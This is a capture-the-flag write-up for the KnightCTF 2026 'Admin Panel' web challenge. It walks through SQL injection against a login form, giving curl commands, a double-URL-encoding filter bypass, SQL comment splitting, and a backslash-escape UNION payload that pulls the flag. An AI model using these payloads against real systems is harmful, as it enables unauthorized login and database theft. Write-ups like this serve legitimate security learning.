# Admin Panel - KnightCTF 2026 Writeup

**Challenge:** Admin Panel
**Category:** Web
**Points:** 100
**Solves:** 161
**Author:** badhacker0x1

---

## TL;DR

SQL injection using backslash escape technique. The backslash `\` in the username field escapes the closing quote, allowing the password field to contain raw SQL that gets executed.

**Payload:**
```
username=\&password=UNION SELECT value, 2 FROM flag #
```

---

## The Challenge

We're given a simple login page at `http://50.116.19.213:3000/` with username and password fields. The goal? Login and get the flag.

Simple enough, right? *Narrator: It was not simple.*

---

## Initial Recon

First things first - let's see what we're dealing with.

```bash
curl -v http://50.116.19.213:3000/login
```

Response headers reveal:
```
Server: Werkzeug/3.1.5 Python/3.12.5
```

So we're looking at a **Flask/Python** backend. Good to know.

The login form is straightforward - POST to `/login` with `username` and `password` parameters.

---

## Finding the SQL Injection

Trying basic SQL injection payloads:

```bash
curl -X POST http://50.116.19.213:3000/login \
  -d "username=' OR 1=1--&password=test"
```

Response: `Not injectable`

Okay, there's a filter. Let's try some bypasses...

### Double URL Encoding Works!

After some testing, double URL encoding bypasses the filter:

```bash
curl -X POST http://50.116.19.213:3000/login \
  -d "username=%2527%2520OR%25201=1--%2523&password=test"
```

Where:
- `%2527` → `%27` → `'`
- `%2520` → `%20` → (space)
- `%2523` → `%23` → `#`

Response: `No user`

Progress! "No user" means our SQL executed, but authentication failed.

### Mapping the Database

Using UNION injection, we can probe the database:

```sql
' UNION SELECT 1,2,3#
```

This works! There's a `flag` table with columns including something that holds our prize.

We also discovered the `password` keyword is filtered, but `pas/**/sword` bypasses it (SQL comment splitting).

---

## The Rabbit Hole (What Didn't Work)

Here's where we spent *way too much time*...

### The Password Problem

The backend uses `werkzeug.security.check_password_hash()` to verify passwords. This means:

1. The database stores a password hash
2. We need to provide the matching plaintext
3. Or somehow inject our own valid hash

**Problem:** Werkzeug hashes are 45+ characters minimum:
```
pbkdf2:sha256:1$x$7f6d12bd9efef54425fc5413baf29940387651666e5f4334d66bfd9b9a89b3c7
```

But the filter blocks strings longer than ~28 characters. We literally cannot inject a valid hash.

### What We Tried (and Failed)

- ❌ 1000+ password guesses (rockyou, CTF-specific, author-related)
- ❌ Constructing hash with CONCAT (blocked)
- ❌ Using CHAR() to build strings (max 8 chars)
- ❌ Hex encoding (length limit still applies)
- ❌ Time-based blind SQLi (SLEEP/BENCHMARK filtered)
- ❌ Error-based extraction (errors normalized to "No user")
- ❌ Various header manipulations
- ❌ Parameter pollution

We were so deep in the weeds trying to crack the hash or construct one, we missed the actual solution entirely.

---

## The Actual Solution

The real bypass is elegantly simple: **backslash escape injection**.

### How It Works

Consider the backend SQL query:
```sql
SELECT * FROM users WHERE username='[input1]' AND password='[input2]'
```

Now, what if we send:
- `username=\`
- `password=UNION SELECT value, 2 FROM flag #`

The query becomes:
```sql
SELECT * FROM users WHERE username='\' AND password='UNION SELECT value, 2 FROM flag #'
```

Here's the magic: **the backslash escapes the closing quote**.

In SQL (and many languages), `\'` means "a literal quote character, not a string terminator."

So the query actually parses as:

```sql
SELECT * FROM users WHERE username='[GIANT STRING]' UNION SELECT value, 2 FROM flag #'
                                    ↑                                              ↑
                          starts here                                    # comments this out
```

The "username" becomes the literal string `\' AND password='` and our UNION SELECT executes freely!

### The Winning Payload

```bash
curl -X POST "http://50.116.19.213:3000/login" \
  -d "username=\&password=UNION SELECT value, 2 FROM flag #"
```

And just like that, the flag appears.

---

## Key Takeaways

### What We Learned

1. **Don't fixate on one technique.** We were so focused on double URL encoding and hash construction that we missed the simpler backslash bypass.

2. **The column was `value`, not `flag`.** Always enumerate properly.

3. **2 columns, not 3.** Our assumptions about the table structure were wrong.

4. **Backslash escape is powerful.** When filters block quotes, backslash can turn the query structure inside out.

### The Backslash Technique Explained

Normal injection tries to:
```
Break out of string → Add malicious SQL → Comment the rest
' UNION SELECT ... --
```

Backslash injection instead:
```
Escape the closing quote → Let the NEXT input field contain raw SQL
\ (in field 1) → SQL HERE (in field 2)
```

It's a different mental model - you're not "breaking out," you're "extending" the string to swallow the query structure.

---

## Why the Filters Didn't Catch It

The filter was looking for:
- Single quotes (`'`, `%27`, `%2527`)
- Common SQL keywords in suspicious patterns
- Long strings

But `\` followed by a clean password field with SQL doesn't match those patterns. The quote never appears in our input - we're *using* the quote that's already in the query!

---

## Final Thoughts

This challenge was a good reminder that:
- Simple solutions exist even when you're deep in complex exploitation attempts
- SQL injection has many forms beyond the classic `' OR 1=1--`
- Sometimes stepping back and trying a completely different approach is better than grinding on one technique

GG to badhacker0x1 for a clever challenge!

---

**Flag:** `KCTF{...}` *(redacted)*

**Tools Used:** curl, brain (eventually)

**Time Spent:** Way too long because we overthought it 😅
